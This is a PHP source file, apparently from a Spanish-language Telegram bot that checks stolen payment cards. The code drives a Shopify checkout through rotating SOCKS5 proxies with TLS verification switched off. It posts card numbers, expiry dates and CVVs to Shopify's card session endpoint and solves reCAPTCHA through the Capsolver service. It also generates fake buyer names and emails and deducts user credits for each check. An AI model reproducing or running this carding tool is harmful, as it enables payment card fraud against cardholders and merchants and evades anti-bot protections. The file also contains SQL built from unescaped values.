curl_setopt($ch, CURLOPT_PROXYUSERPWD, $rotate);
curl_setopt($ch, CURLOPT_URL, $url);
curl_setopt($ch, CURLOPT_USERAGENT, $ua);
$headers = array();
$headers[] = 'Host: '.$pag_host.'';
$headers[] = 'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8';
$headers[] = 'Referer: https://'.$pag_host.'/';
$headers[] = 'Content-Type: application/x-www-form-urlencoded';
$headers[] = 'Origin: https://'.$pag_host.'';
curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, 0);
curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
curl_setopt($ch, CURLOPT_CONNECTTIMEOUT, 30);
curl_setopt($ch, CURLOPT_TIMEOUT, 60);
curl_setopt($ch, CURLOPT_COOKIEFILE, $cookies);
curl_setopt($ch, CURLOPT_COOKIEJAR, $cookies);
curl_setopt($ch, CURLOPT_POSTFIELDS, '_method=patch&authenticity_token='.urlencode($TOKEN).'&previous_step=contact_information&step=shipping_method&checkout%5Bemail%5D='.urlencode($email).'&checkout%5Bbuyer_accepts_marketing%5D=0&checkout%5Bbuyer_accepts_marketing%5D=1&checkout%5Bshipping_address%5D%5Bfirst_name%5D=&checkout%5Bshipping_address%5D%5Blast_name%5D=&checkout%5Bshipping_address%5D%5Baddress1%5D=&checkout%5Bshipping_address%5D%5Baddress2%5D=&checkout%5Bshipping_address%5D%5Bcity%5D=&checkout%5Bshipping_address%5D%5Bcountry%5D=&checkout%5Bshipping_address%5D%5Bprovince%5D=&checkout%5Bshipping_address%5D%5Bzip%5D=&checkout%5Bshipping_address%5D%5Bphone%5D=&checkout%5Bshipping_address%5D%5Bcountry%5D='.urlencode($country).'&checkout%5Bshipping_address%5D%5Bfirst_name%5D='.$firstname.'&checkout%5Bshipping_address%5D%5Blast_name%5D='.$lastname.'&checkout%5Bshipping_address%5D%5Baddress1%5D='.urlencode($street).'&checkout%5Bshipping_address%5D%5Baddress2%5D=&checkout%5Bshipping_address%5D%5Bcity%5D='.urlencode($city).'&checkout%5Bshipping_address%5D%5Bprovince%5D='.$regioncode.'&checkout%5Bshipping_address%5D%5Bzip%5D='.$zip.'&checkout%5Bshipping_address%5D%5Bphone%5D='.urlencode($phone).'&checkout%5Bremember_me%5D=&checkout%5Bremember_me%5D=0&g-recaptcha-response='.$captcha.'&checkout%5Bclient_details%5D%5Bbrowser_width%5D=1366&checkout%5Bclient_details%5D%5Bbrowser_height%5D=681&checkout%5Bclient_details%5D%5Bjavascript_enabled%5D=1&checkout%5Bclient_details%5D%5Bcolor_depth%5D=24&checkout%5Bclient_details%5D%5Bjava_enabled%5D=false&checkout%5Bclient_details%5D%5Bbrowser_tz%5D=300');
$curl = curl_exec($ch);

goto a;
}

$ch = curl_init();
curl_setopt($ch, CURLOPT_PROXY, $socks5);
curl_setopt($ch, CURLOPT_PROXYUSERPWD, $rotate);
curl_setopt($ch, CURLOPT_URL, $url);
curl_setopt($ch, CURLOPT_USERAGENT, $ua);
$headers = array();
$headers[] = 'Host: '.$pag_host.'';
$headers[] = 'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8';
$headers[] = 'Referer: https://'.$pag_host.'/';
$headers[] = 'Content-Type: application/x-www-form-urlencoded';
$headers[] = 'Origin: https://'.$pag_host.'';
curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, 0);
curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
curl_setopt($ch, CURLOPT_CONNECTTIMEOUT, 30);
curl_setopt($ch, CURLOPT_TIMEOUT, 60);
curl_setopt($ch, CURLOPT_AUTOREFERER, true);
curl_setopt($ch, CURLOPT_COOKIEFILE, $cookies);
curl_setopt($ch, CURLOPT_COOKIEJAR, $cookies);
curl_setopt($ch, CURLOPT_POSTFIELDS, '_method=patch&authenticity_token='.urlencode($TOKEN).'&previous_step=contact_information&step=shipping_method&checkout%5Bemail%5D='.urlencode($email).'&checkout%5Bbuyer_accepts_marketing%5D=0&checkout%5Bbuyer_accepts_marketing%5D=1&checkout%5Bshipping_address%5D%5Bfirst_name%5D=&checkout%5Bshipping_address%5D%5Blast_name%5D=&checkout%5Bshipping_address%5D%5Baddress1%5D=&checkout%5Bshipping_address%5D%5Baddress2%5D=&checkout%5Bshipping_address%5D%5Bcity%5D=&checkout%5Bshipping_address%5D%5Bcountry%5D=&checkout%5Bshipping_address%5D%5Bprovince%5D=&checkout%5Bshipping_address%5D%5Bzip%5D=&checkout%5Bshipping_address%5D%5Bphone%5D=&checkout%5Bshipping_address%5D%5Bcountry%5D='.urlencode($country).'&checkout%5Bshipping_address%5D%5Bfirst_name%5D='.$firstname.'&checkout%5Bshipping_address%5D%5Blast_name%5D='.$lastname.'&checkout%5Bshipping_address%5D%5Baddress1%5D='.urlencode($street).'&checkout%5Bshipping_address%5D%5Baddress2%5D=&checkout%5Bshipping_address%5D%5Bcity%5D='.urlencode($city).'&checkout%5Bshipping_address%5D%5Bprovince%5D='.$regioncode.'&checkout%5Bshipping_address%5D%5Bzip%5D='.$zip.'&checkout%5Bshipping_address%5D%5Bphone%5D='.urlencode($phone).'&checkout%5Bremember_me%5D=&checkout%5Bremember_me%5D=0&checkout%5Bclient_details%5D%5Bbrowser_width%5D=1366&checkout%5Bclient_details%5D%5Bbrowser_height%5D=681&checkout%5Bclient_details%5D%5Bjavascript_enabled%5D=1&checkout%5Bclient_details%5D%5Bcolor_depth%5D=24&checkout%5Bclient_details%5D%5Bjava_enabled%5D=false&checkout%5Bclient_details%5D%5Bbrowser_tz%5D=300');
$curl = curl_exec($ch);

a:

$TOKEN = GetStr($curl, 'authenticity_token" value="', '"');
$shipping_method = getStr($curl, '<div class="radio-wrapper" data-shipping-method="', '"');


if($TOKEN == "null"|| $shipping_method== "null"){
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_PROXY, $socks5);
    curl_setopt($ch, CURLOPT_PROXYUSERPWD, $rotate);
    curl_setopt($ch, CURLOPT_URL, "$url?previous_step=contact_information&step=shipping_method");
    curl_setopt($ch, CURLOPT_USERAGENT, $ua);
    curl_setopt($ch, CURLOPT_CUSTOMREQUEST, 'GET');
    $headers = array();
    $headers[] = 'Host: '.$pag_host.'';
    $headers[] = 'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8';
    curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
    curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, 0);
    curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
    curl_setopt($ch, CURLOPT_CONNECTTIMEOUT, 30);
    curl_setopt($ch, CURLOPT_TIMEOUT, 60);
    curl_setopt($ch, CURLOPT_AUTOREFERER, true);
    curl_setopt($ch, CURLOPT_COOKIEFILE, $cookies);
    curl_setopt($ch, CURLOPT_COOKIEJAR, $cookies);
    $curl = curl_exec($ch);
    $TOKEN = GetStr($curl, 'authenticity_token" value="', '"');
    $shipping_method = getStr($curl, '<div class="radio-wrapper" data-shipping-method="', '"');
}if($TOKEN == "null"|| $shipping_method== "null"){

    $ch = curl_init();
    curl_setopt($ch, CURLOPT_PROXY, $socks5);
    curl_setopt($ch, CURLOPT_PROXYUSERPWD, $rotate);
    curl_setopt($ch, CURLOPT_URL, "$url/shipping_rates?step=shipping_method");
    curl_setopt($ch, CURLOPT_USERAGENT, $ua);
    curl_setopt($ch, CURLOPT_CUSTOMREQUEST, 'GET');
    $headers = array();
    $headers[] = 'Host: '.$pag_host.'';
    $headers[] = 'Accept: */*';
    $headers[] = 'Referer: https://'.$pag_host.'/';
    $headers[] = 'X-Requested-With: XMLHttpRequest';
    curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
    curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, 0);
    curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
    curl_setopt($ch, CURLOPT_CONNECTTIMEOUT, 30);
    curl_setopt($ch, CURLOPT_TIMEOUT, 60);
    curl_setopt($ch, CURLOPT_AUTOREFERER, true);
    curl_setopt($ch, CURLOPT_COOKIEFILE, $cookies);
    curl_setopt($ch, CURLOPT_COOKIEJAR, $cookies);
    $curl = curl_exec($ch);
    
    sleep(3); 
    
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_PROXY, $socks5);
    curl_setopt($ch, CURLOPT_PROXYUSERPWD, $rotate);
    curl_setopt($ch, CURLOPT_URL, "$url/shipping_rates?step=shipping_method");
    curl_setopt($ch, CURLOPT_USERAGENT, $ua);
    curl_setopt($ch, CURLOPT_CUSTOMREQUEST, 'GET');
    $headers = array();
    $headers[] = 'Host: '.$pag_host.'';
    $headers[] = 'Referer: https://'.$pag_host.'/';
    $headers[] = 'X-Requested-With: XMLHttpRequest';
    curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
    curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, 0);
    curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
    curl_setopt($ch, CURLOPT_CONNECTTIMEOUT, 30);
    curl_setopt($ch, CURLOPT_TIMEOUT, 60);
    curl_setopt($ch, CURLOPT_AUTOREFERER, true);
    curl_setopt($ch, CURLOPT_COOKIEFILE, $cookies);
    curl_setopt($ch, CURLOPT_COOKIEJAR, $cookies);
    $curl = curl_exec($ch);
    $TOKEN = GetStr($curl, 'authenticity_token" value="', '"');
    $shipping_method = getStr($curl, '<div class="radio-wrapper" data-shipping-method="', '"');
}

//TOKEN: $TOKEN \n shipping_method : $shipping_method";

$ch = curl_init();
curl_setopt($ch, CURLOPT_PROXY, $socks5);
curl_setopt($ch, CURLOPT_PROXYUSERPWD, $rotate);
curl_setopt($ch, CURLOPT_URL, $url);
curl_setopt($ch, CURLOPT_USERAGENT, $ua);
curl_setopt($ch, CURLOPT_POST, 1);
$headers = array();
$headers[] = 'Host: '.$pag_host.'';
$headers[] = 'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8';
$headers[] = 'Referer: https://'.$pag_host.'/';
$headers[] = 'Content-Type: application/x-www-form-urlencoded';
$headers[] = 'Origin: https://'.$pag_host.'';
curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, 0);
curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
curl_setopt($ch, CURLOPT_CONNECTTIMEOUT, 30);
curl_setopt($ch, CURLOPT_TIMEOUT, 60);
curl_setopt($ch, CURLOPT_AUTOREFERER, true);
curl_setopt($ch, CURLOPT_COOKIEFILE, $cookies);
curl_setopt($ch, CURLOPT_COOKIEJAR, $cookies);
curl_setopt($ch, CURLOPT_POSTFIELDS, '_method=patch&authenticity_token='.urlencode($TOKEN).'&previous_step=shipping_method&step=payment_method&checkout%5Bshipping_rate%5D%5Bid%5D='.urlencode($shipping_method).'&checkout%5Bclient_details%5D%5Bbrowser_width%5D=506&checkout%5Bclient_details%5D%5Bbrowser_height%5D=681&checkout%5Bclient_details%5D%5Bjavascript_enabled%5D=1&checkout%5Bclient_details%5D%5Bcolor_depth%5D=24&checkout%5Bclient_details%5D%5Bjava_enabled%5D=false&checkout%5Bclient_details%5D%5Bbrowser_tz%5D=300');
$curl = curl_exec($ch);
$total = GetStr($curl, 'data-checkout-payment-due-target="', '"');
$payment_gateway = getStr($curl, 'payment_gateway_', '"');

if($total == "null" OR $payment_gateway == "null"){
$ch = curl_init();
curl_setopt($ch, CURLOPT_PROXY, $socks5);
curl_setopt($ch, CURLOPT_PROXYUSERPWD, $rotate);
curl_setopt($ch, CURLOPT_URL, "$url?step=payment_method");
curl_setopt($ch, CURLOPT_USERAGENT, $ua);
curl_setopt($ch, CURLOPT_CUSTOMREQUEST, 'GET');
$headers = array();
$headers[] = 'Host: '.$pag_host.'';
$headers[] = 'Referer: https://'.$pag_host.'/';
curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, 0);
curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
curl_setopt($ch, CURLOPT_CONNECTTIMEOUT, 30);
curl_setopt($ch, CURLOPT_TIMEOUT, 60);
curl_setopt($ch, CURLOPT_AUTOREFERER, true);
curl_setopt($ch, CURLOPT_COOKIEFILE, $cookies);
curl_setopt($ch, CURLOPT_COOKIEJAR, $cookies);
$curl = curl_exec($ch);
$total = GetStr($curl, 'data-checkout-payment-due-target="', '"');
$payment_gateway = getStr($curl, 'payment_gateway_', '"');
}

//total: $total \n payment_gateway : $payment_gateway";

$ch = curl_init();
curl_setopt($ch, CURLOPT_PROXY, $socks5);
curl_setopt($ch, CURLOPT_PROXYUSERPWD, $rotate);
curl_setopt($ch, CURLOPT_URL, 'https://deposit.us.shopifycs.com/sessions');
curl_setopt($ch, CURLOPT_USERAGENT, $ua);
curl_setopt($ch, CURLOPT_POST, 1);
$headers = array();
$headers[] = 'Host: deposit.us.shopifycs.com';
$headers[] = 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:123.0) Gecko/20100101 Firefox/123.0';
$headers[] = 'Accept: application/json';
$headers[] = 'Referer: https://checkout.shopifycs.com/';
$headers[] = 'Content-Type: application/json';
$headers[] = 'Origin: https://checkout.shopifycs.com';
curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, 0);
curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
curl_setopt($ch, CURLOPT_CONNECTTIMEOUT, 30);
curl_setopt($ch, CURLOPT_TIMEOUT, 60);
curl_setopt($ch, CURLOPT_AUTOREFERER, true);
curl_setopt($ch, CURLOPT_COOKIEFILE, $cookies);
curl_setopt($ch, CURLOPT_COOKIEJAR, $cookies);
curl_setopt($ch, CURLOPT_POSTFIELDS, '{"credit_card":{"number":"'.$cc.'","name":"'.$firstname.' '.$lastname.'","month":'.$mes.',"year":'.$ano.',"verification_value":"'.$cvv.'"},"payment_session_scope":"'.$pag_host.'"}');
$curl = curl_exec($ch);
$id_sh = getStr($curl, '"id":"', '"');
//id_sh: $id_sh \n";

$ch = curl_init();
curl_setopt($ch, CURLOPT_PROXY, $socks5);
curl_setopt($ch, CURLOPT_PROXYUSERPWD, $rotate);
curl_setopt($ch, CURLOPT_URL, $url);
curl_setopt($ch, CURLOPT_POST, 1);
$headers = array();
$headers[] = 'Host: '.$pag_host.'';
$headers[] = 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:123.0) Gecko/20100101 Firefox/123.0';
$headers[] = 'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8';
$headers[] = 'Referer: https://'.$pag_host.'/';
$headers[] = 'Content-Type: application/x-www-form-urlencoded';
$headers[] = 'Origin: https://'.$pag_host.'';
curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, 0);
curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
curl_setopt($ch, CURLOPT_CONNECTTIMEOUT, 30);
curl_setopt($ch, CURLOPT_TIMEOUT, 60);
curl_setopt($ch, CURLOPT_AUTOREFERER, true);
curl_setopt($ch, CURLOPT_COOKIEFILE, $cookies);
curl_setopt($ch, CURLOPT_COOKIEJAR, $cookies);
curl_setopt($ch, CURLOPT_POSTFIELDS, '_method=patch&authenticity_token='.$TOKEN.'&previous_step=payment_method&step=&s='.$id_sh.'&checkout%5Bpayment_gateway%5D='.$payment_gateway.'&checkout%5Bcredit_card%5D%5Bvault%5D=false&checkout%5Bdifferent_billing_address%5D=false&checkout%5Btotal_price%5D='.$total.'&checkout_submitted_request_url=&checkout_submitted_page_id=&complete=1&checkout%5Bclient_details%5D%5Bbrowser_width%5D=506&checkout%5Bclient_details%5D%5Bbrowser_height%5D=681&checkout%5Bclient_details%5D%5Bjavascript_enabled%5D=1&checkout%5Bclient_details%5D%5Bcolor_depth%5D=24&checkout%5Bclient_details%5D%5Bjava_enabled%5D=false&checkout%5Bclient_details%5D%5Bbrowser_tz%5D=300');
$curl = curl_exec($ch);
sleep(5);

if(substr_count($curl, "grecaptcha.render")){
//Procesando solution...";
$SITEKEY = GetStr($curl, 'sitekey: "', '"');
$cursl = GetStr($curl, 'var recaptchaCallback = function() {', '//]]>');
$s = GetStr($cursl, "s: '", "'");


$data = [
    'clientKey' => CAPSOLVER_API_KEY,
    'task' => [
        'type' => 'ReCaptchaV2EnterpriseTaskProxyLess',
        'websiteURL' => $url,
        "websiteKey" => $SITEKEY,
        'enterprisePayload' =>  [
            "s" => $s
      ],
    ],
];

$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, 'https://api.capsolver.com/createTask');
curl_setopt($ch, CURLOPT_POST, 1);
curl_setopt($ch, CURLOPT_HTTPHEADER,  [
    'Host: api.capsolver.com',
    'Content-Type: application/json'
]);
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, 0);
curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
curl_setopt($ch, CURLOPT_POSTFIELDS, json_encode($data));
$curl = curl_exec($ch);
$js = json_decode($curl, true);
$taskId = $js["taskId"];

while (true) {

sleep(2);

$data = [
    'clientKey' => '',
    'taskId' => $taskId,
];


$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, 'https://api.capsolver.com/getTaskResult');
curl_setopt($ch, CURLOPT_POST, 1);
curl_setopt($ch, CURLOPT_HTTPHEADER,  [
    'Host: api.capsolver.com',
    'Content-Type: application/json'
]);
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, 0);
curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
curl_setopt($ch, CURLOPT_POSTFIELDS, json_encode($data));
$curl = curl_exec($ch);
$js = json_decode($curl, true);
$status = $js["status"];

if ($status != "processing") {
    break;
}
}

$captcha = $js["solution"]['gRecaptchaResponse'];
//\n";
//Finish ... recaptcha";
//\n";
//gRecaptchaResponse : $captcha";
//\n";

$ch = curl_init();
curl_setopt($ch, CURLOPT_PROXY, $socks5);
curl_setopt($ch, CURLOPT_PROXYUSERPWD, $rotate);
curl_setopt($ch, CURLOPT_URL, $url);
curl_setopt($ch, CURLOPT_USERAGENT, $ua);
$headers = array();
$headers[] = 'Host: '.$pag_host.'';
$headers[] = 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:123.0) Gecko/20100101 Firefox/123.0';
$headers[] = 'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8';
$headers[] = 'Referer: https://'.$pag_host.'/';
$headers[] = 'Content-Type: application/x-www-form-urlencoded';
$headers[] = 'Origin: https://'.$pag_host.'';
curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, 0);
curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
curl_setopt($ch, CURLOPT_CONNECTTIMEOUT, 30);
curl_setopt($ch, CURLOPT_TIMEOUT, 60);
curl_setopt($ch, CURLOPT_COOKIEFILE, $cookies);
curl_setopt($ch, CURLOPT_COOKIEJAR, $cookies);
curl_setopt($ch, CURLOPT_POSTFIELDS, '_method=patch&authenticity_token='.$TOKEN.'&previous_step=payment_method&step=&s=&checkout%5Bpayment_gateway%5D='.$payment_gateway.'&checkout%5Bcredit_card%5D%5Bvault%5D=false&checkout%5Bdifferent_billing_address%5D=false&g-recaptcha-response='.$captcha.'&checkout%5Btotal_price%5D='.$total.'&checkout_submitted_request_url=&checkout_submitted_page_id=&complete=1&checkout%5Bclient_details%5D%5Bbrowser_width%5D=506&checkout%5Bclient_details%5D%5Bbrowser_height%5D=681&checkout%5Bclient_details%5D%5Bjavascript_enabled%5D=1&checkout%5Bclient_details%5D%5Bcolor_depth%5D=24&checkout%5Bclient_details%5D%5Bjava_enabled%5D=false&checkout%5Bclient_details%5D%5Bbrowser_tz%5D=300');
$curl = curl_exec($ch);

}

$ch = curl_init();
curl_setopt($ch, CURLOPT_PROXY, $socks5);
curl_setopt($ch, CURLOPT_PROXYUSERPWD, $rotate);
curl_setopt($ch, CURLOPT_URL, "$url/processing");
curl_setopt($ch, CURLOPT_USERAGENT, $ua);
curl_setopt($ch, CURLOPT_CUSTOMREQUEST, 'GET');
$headers = array();
$headers[] = 'Host: '.$pag_host.'';
$headers[] = 'Accept: */*';
$headers[] = 'Referer: https://'.$pag_host.'/';
curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, 0);
curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
curl_setopt($ch, CURLOPT_COOKIEFILE, $cookies);
curl_setopt($ch, CURLOPT_COOKIEJAR, $cookies);
$curl = curl_exec($ch);

sleep(1);


$ch = curl_init();
curl_setopt($ch, CURLOPT_PROXY, $socks5);
curl_setopt($ch, CURLOPT_PROXYUSERPWD, $rotate);
curl_setopt($ch, CURLOPT_URL, "$url/processing?from_processing_page=1");
curl_setopt($ch, CURLOPT_USERAGENT, $ua);
curl_setopt($ch, CURLOPT_CUSTOMREQUEST, 'GET');
$headers = array();
$headers[] = 'Host: '.$pag_host.'';
$headers[] = 'Accept: */*';
$headers[] = 'Referer: https://'.$pag_host.'/';
curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, 0);
curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
curl_setopt($ch, CURLOPT_COOKIEFILE, $cookies);
curl_setopt($ch, CURLOPT_COOKIEJAR, $cookies);
$curl = curl_exec($ch);
sleep(3);

return $curl;
}



function generarPassword($longitud) {
  $caracteres = '0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ';
  $password = '';
  for ($i = 0; $i < $longitud; $i++) {
    $password .= $caracteres[rand(0, strlen($caracteres) - 1)];
  }
  return $password;
}
// Ejemplo de uso para generar una contraseña de 8 caracteres
function forward_message_to_all_groups($message_id) {

    global $roles;

    $query = "SELECT iduser FROM userpublic";
    $result = @pg_query($roles, $query);

    if ($result) {
        while ($row = pg_fetch_assoc($result)) {
            $chatId = $row['iduser'];
            bot('forwardMessage', [
                'chat_id' => $chatId,
                'from_chat_id' => -1001963171571,
                'message_id' => $message_id,
            ]);
        }
    }
}
function generar_correo_aleatorio() {
  $nombre = generar_nombre_aleatorio();
  $proveedores = array('gmail.com', 'hotmail.com');
  $proveedor = $proveedores[array_rand($proveedores)];
  $correo = strtolower($nombre) . '@' . $proveedor;
  return $correo;
}  




function ProxyStateR_S() {
    global $chatId, $messageidtoedit, $message_id; 
    
    $socks5 = ProxyManager::getSocks5();
    $rotate = ProxyManager::getRotate();
    
    $url = "https://httpbin.org/ip"; 
    
    $ch = curl_init();
    if (!empty($socks5)) {
        curl_setopt($ch, CURLOPT_PROXY, $socks5);
    }
    if (!empty($rotate)) {
        curl_setopt($ch, CURLOPT_PROXYUSERPWD, $rotate); 
    }
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
    curl_setopt($ch, CURLOPT_TIMEOUT, 10);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, 0);
    curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
    
    $ip1 = curl_exec($ch);
    $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);
    
    if (empty($ip1) || $httpCode != 200) { 
        bot('editMessageText', [
            'chat_id' => $chatId,
            'message_id' => $messageidtoedit,
            'text' => "<b>Proxy Dead⚠️</b>",
            'parse_mode' => 'html',
            'reply_to_message_id' => $message_id
        ]);
        die();   
    }
}



function restarCredito($userId) {
    global $roles;
    $ress = Credis($userId);
    $cre = $ress['creditos'];
    $restacredi = $cre - 3;
    $sql = "UPDATE creditos set creditos = '$restacredi' WHERE userdid = '$userId'";
    $result21 = pg_query($roles, $sql);
    $ress = Credis($userId);
    $creditosRestantes = $ress['creditos'];
    return $creditosRestantes;
}

function p_rce($userId, $num) {
    global $roles;
    $ress = Credis($userId);
    $cre = $ress['creditos'];
    $restacredi = $cre - $num;
    $sql = "UPDATE creditos set creditos = '$restacredi' WHERE userdid = '$userId'";
    $result21 = pg_query($roles, $sql);
    $ress = Credis($userId);
    $creditosRestantes = $ress['creditos'];
    return $creditosRestantes;
}



function resdead($userId) {
    global $roles;
    $ress = Credis($userId);
    $cre = $ress['creditos'];
    $restacredi = $cre - 1;
    $sql = "UPDATE creditos set creditos = '$restacredi' WHERE userdid = '$userId'";
    $result21 = pg_query($roles, $sql);
    $ress = Credis($userId);
    $creditosRestantes = $ress['creditos'];
    return $creditosRestantes;
}
function generar_nombre_aleatorio() {
    $longitud = rand(5, 10); // longitud del nombre entre 5 y 10 caracteres
    $vocales = array('a', 'e', 'i', 'o', 'u');
    $consonantes = array('b', 'c', 'd', 'f', 'g', 'h', 'j', 'k', 'l', 'm', 'n', 'p', 'r', 's', 't', 'v', 'w', 'x', 'y', 'z');
    
    $nombre = '';
    
    // Agregar una consonante al inicio
    $nombre .= $consonantes[array_rand($consonantes)];
    
    // Generar la mitad de las letras como consonantes y la otra mitad como vocales
    for ($i = 1; $i < $longitud; $i++) {
      if ($i % 2 == 0) {
        $nombre .= $consonantes[array_rand($consonantes)];
      } else {
        $nombre .= $vocales[array_rand($vocales)];
      }
    }
    
    // Convertir la primera letra en mayúscula
    $nombre = ucfirst($nombre);
    
    return $nombre;
  }
function roles($user){ 
    global $roles; 
    $user = pg_escape_string($roles, $user);
    $rolesu = "SELECT roles FROM userrita WHERE useid= '$user'"; 
    $res = @pg_query($roles, $rolesu); 
    if ($res && pg_num_rows($res) != 0) { 
        while ($fila = pg_fetch_array($res)) { 
            return $fila['roles'];
        }
    }else{
        return False;
    }
}
function checkCardType($cardNumber) {
    global $keyboard; global $message_id; global $chatId;
  // Eliminamos los espacios en blanco y los guiones del número de la tarjeta
  $cardNumber = str_replace(array(' ', '-'), '', $cardNumber);
  
  // Definimos un array con los prefijos de los diferentes tipos de tarjeta
  $cardTypes = array(
    'visa' => '/^4[0-9]{12}(?:[0-9]{3})?$/',
    'mastercard' => '/^5[1-5][0-9]{14}$/',
    'amex' => '/^3[47][0-9]{13}$/',
    'discover' => '/^6(?:011|5[0-9]{2})[0-9]{12}$/'
  );
  
  // Recorremos el array de prefijos y verificamos si el número de la tarjeta coincide con alguno de ellos
  foreach($cardTypes as $cardType => $pattern) {
    if(preg_match($pattern, $cardNumber)) {
      return $cardType;
    }
  }
  
  // Si no se encuentra ningún prefijo que coincida, devolvemos "unknown"
  return reply_to($chatId, $message_id,$keyboard,'<b>Este bot solo soporta Amex, Visa, MasterCard y Discover.</b>');
}
#------------------------------------------------------------------------------#

        
#------------------------------------------------------------------------------#
function is_registerv(){
    global $userId,$message_id,$chatId;
    if (true != FreeUserRegister($userId) && true != verifiAdmin($userId) && true != veritimepremium($userId)) {
        bot('sendMessage', [
            'chat_id' => $chatId,
            'reply_to_message_id' => $message_id,
            'parse_mode' => 'HTML',
            'text' => "<b>No estás registrado, usa el comando /register</b>"
        ]);
        die(); // Opcional: puedes decidir si quieres detener la ejecución después de mostrar el mensaje.
    }
}
        
        
function IS_BANNED($userId, $chatId, $message_id) {
    if ($userId == verifniBan($userId)) {
        reply_to($chatId,$message_id,$keyboard,"<b>You are Banned from the bot: $userId</b>");
        die();
    }
}
        
#------------------------------------------------------------------------------#
function is_bin_banned(){
    global $lista,$message_id,$chatId;
    $bin = clea_cc(substr($lista, 0,6));
    $bines = bannedbin($bin);
    if($bines == true){
        bot('sendMessage', [
                'chat_id' =>$chatId,
